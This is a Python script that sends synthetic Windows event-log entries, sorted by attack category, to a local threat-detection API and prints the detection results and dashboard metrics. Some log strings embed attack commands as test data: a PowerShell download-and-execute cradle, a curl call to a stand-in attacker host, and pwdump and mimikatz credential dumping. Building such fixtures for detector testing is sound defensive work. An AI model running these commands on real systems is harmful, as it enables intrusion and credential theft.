import requests
import json
from datetime import datetime, timedelta

API_BASE = 'http://localhost:5000'

# Different threat categories with realistic log entries
threat_scenarios = [
    {
        'category': 'Brute Force Attack',
        'logs': [
            'EventID: 4625 | Account Name: user1 | Source Address: 192.168.1.50 | Failure Reason: Invalid password - attempt 1',
            'EventID: 4625 | Account Name: user1 | Source Address: 192.168.1.50 | Failure Reason: Invalid password - attempt 2',
            'EventID: 4625 | Account Name: user1 | Source Address: 192.168.1.50 | Failure Reason: Invalid password - attempt 3',
            'EventID: 4625 | Account Name: admin | Source Address: 192.168.1.50 | Failure Reason: Invalid password - attempt 4',
        ]
    },
    {
        'category': 'Privilege Escalation',
        'logs': [
            'EventID: 4688 | Process created: C:\\Windows\\System32\\powershell.exe | Parent: explorer.exe | Command: powershell -NoProfile -ExecutionPolicy Bypass -Command IEX(New-Object Net.WebClient).DownloadString',
            'EventID: 4728 | A member was added to a security-enabled global group | Administrator',
            'EventID: 4720 | A user account was created | NewAdmin_Shadow',
        ]
    },
    {
        'category': 'Data Exfiltration',
        'logs': [
            'EventID: 5156 | Network connection allowed to 203.0.113.200 port 443 | Protocol: TCP | Direction: Outbound | Data: 50GB transferred',
            'EventID: 5156 | Network connection to external IP 198.51.100.50 port 8888 | Protocol: TCP | Unusual traffic pattern detected',
            'EventID: 4688 | Process created: C:\\Windows\\System32\\cmd.exe | Parent: winlogon.exe | Command: cmd /c curl http://attacker.com/data.zip',
        ]
    },
    {
        'category': 'Malware Detection',
        'logs': [
            'EventID: 1 | Image: C:\\Users\\Public\\Downloads\\setup.exe | Hashes: MD5=3b8c6e8a9f4c7d5e6a9b1c2d3e4f5a6b (Known malware)',
            'EventID: 8 | Detection: Ransomware.GenericKD | File: C:\\ProgramData\\update.exe | Action: Blocked',
            'EventID: 11 | File created: C:\\Windows\\Temp\\shell.bat | Suspicious behavior detected',
        ]
    },
    {
        'category': 'Suspicious Service Activity',
        'logs': [
            'EventID: 7035 | The Windows Update service entered the stopped state unexpectedly',
            'EventID: 7036 | The Windows Defender service entered the running state',
            'EventID: 7040 | The start type of the Windows Update service was changed from disabled to auto start',
        ]
    },
    {
        'category': 'Credential Harvesting',
        'logs': [
            'EventID: 4688 | Process created: C:\\Windows\\System32\\lsass.exe | Parent: mimikatz.exe | Suspicious parent process',
            'EventID: 4688 | Process created: C:\\Temp\\pwdump.exe | Command: pwdump 127.0.0.1 > hashes.txt',
            'EventID: 4624 | An account was successfully logged in | Account: SYSTEM | Logon Type: 3 | Source: 192.168.1.100',
        ]
    },
    {
        'category': 'Lateral Movement',
        'logs': [
            'EventID: 5156 | Network connection to 192.168.1.10 port 445 | Protocol: TCP | SMB share enumeration detected',
            'EventID: 5156 | Network connection to 192.168.1.20 port 3389 | Protocol: TCP | RDP connection attempt',
            'EventID: 4624 | An account was successfully logged in | Account: DOMAIN\\attacker | Logon Type: 9 | Network logon from 10.0.0.50',
        ]
    },
    {
        'category': 'Registry Tampering',
        'logs': [
            'EventID: 13 | Registry value modified: HKLM\\System\\CurrentControlSet\\Services\\SharedAccess\\Parameters',
            'EventID: 13 | Registry value modified: HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run',
            'EventID: 12 | Registry object created: HKLM\\SOFTWARE\\WOW6432Node\\Microsoft\\Windows\\CurrentVersion\\Policies',
        ]
    },
    {
        'category': 'Command and Control',
        'logs': [
            'EventID: 5156 | DNS query for command-and-control domain: c2.malicious.com (known C2 server)',
            'EventID: 5156 | Network connection to 178.62.85.200 port 8080 | Beacon pattern detected - suspicious timing',
            'EventID: 22 | DNS query: UPDATE c2.example.net type: A | Suspicious DNS activity',
        ]
    },
    {
        'category': 'Persistence Mechanisms',
        'logs': [
            'EventID: 13 | Registry value modified: HKLM\\System\\CurrentControlSet\\Services\\svchost | Scheduled task created: UpdateChecker',
            'EventID: 15 | File created: C:\\ProgramData\\Startup\\update.bat | Startup folder persistence',
            'EventID: 23 | File deleted: C:\\Users\\Public\\Downloads\\installer.log | Evidence tampering detected',
        ]
    },
]

print("=" * 70)
print("ThreatGuard AI - Multi-Category Threat Ingestion Script")
print("=" * 70)
print()

all_threats = []

for scenario in threat_scenarios:
    category = scenario['category']
    logs = scenario['logs']
    
    print(f"📊 Ingesting threats: {category}")
    print(f"   Logs: {len(logs)}")
    
    try:
        response = requests.post(f'{API_BASE}/ingest-logs', json={
            'log_entries': logs,
            'source': 'windows_comprehensive_scan'
        })
        
        result = response.json()
        threats_count = result.get('threats_detected', 0)
        
        print(f"   ✓ Threats detected: {threats_count}")
        print(f"   Processed: {result.get('logs_processed', 0)} logs")
        
        if result.get('threats'):
            for threat in result['threats']:
                all_threats.append({
                    'category': category,
                    'type': threat.get('threat_score', 'Unknown'),
                    'severity': threat.get('severity', 'Unknown'),
                })
        print()
    except Exception as e:
        print(f"   ✗ Error: {str(e)}")
        print()

# Verify threats in database
print("\n" + "=" * 70)
print("Verifying Threats in Database")
print("=" * 70)
print()

try:
    response = requests.get(f'{API_BASE}/threats/history?limit=100')
    data = response.json()
    
    total_threats = data.get('total_count', 0)
    print(f"Total threats in database: {total_threats}")
    print()
    
    # Categorize by threat type
    threat_by_type = {}
    for threat in data.get('threats', []):
        threat_type = threat.get('type', 'Unknown')
        if threat_type not in threat_by_type:
            threat_by_type[threat_type] = []
        threat_by_type[threat_type].append(threat)
    
    print("Threats by Type:")
    print("-" * 70)
    for threat_type, threats in threat_by_type.items():
        print(f"\n🔴 {threat_type}")
        print(f"   Count: {len(threats)}")
        
        # Group by risk level
        by_risk = {}
        for t in threats:
            risk = t.get('risk_level', 'Unknown')
            by_risk[risk] = by_risk.get(risk, 0) + 1
        
        for risk, count in by_risk.items():
            print(f"   - {risk}: {count} threats")
        
        # Show sample
        if threats:
            sample = threats[0]
            print(f"   Sample ID: {sample.get('id')}")
            print(f"   Confidence: {sample.get('confidence', 0):.2%}")
            print(f"   Mitigated: {sample.get('mitigated', False)}")
    
    print("\n" + "=" * 70)
    print("Dashboard Summary")
    print("=" * 70)
    
    # Get metrics
    metrics_response = requests.get(f'{API_BASE}/metrics/summary')
    metrics = metrics_response.json()
    
    print(f"\nThreats Detected (30d): {metrics.get('threats_detected_30d', 0)}")
    print(f"Model Accuracy: {metrics.get('model_accuracy', 0):.1%}")
    print(f"Critical Incidents: {metrics.get('critical_incidents', 0)}")
    print(f"System Uptime: {metrics.get('system_uptime', 0):.2f}%")
    
    print("\n✓ Script completed successfully!")
    
except Exception as e:
    print(f"✗ Error retrieving threats: {str(e)}")
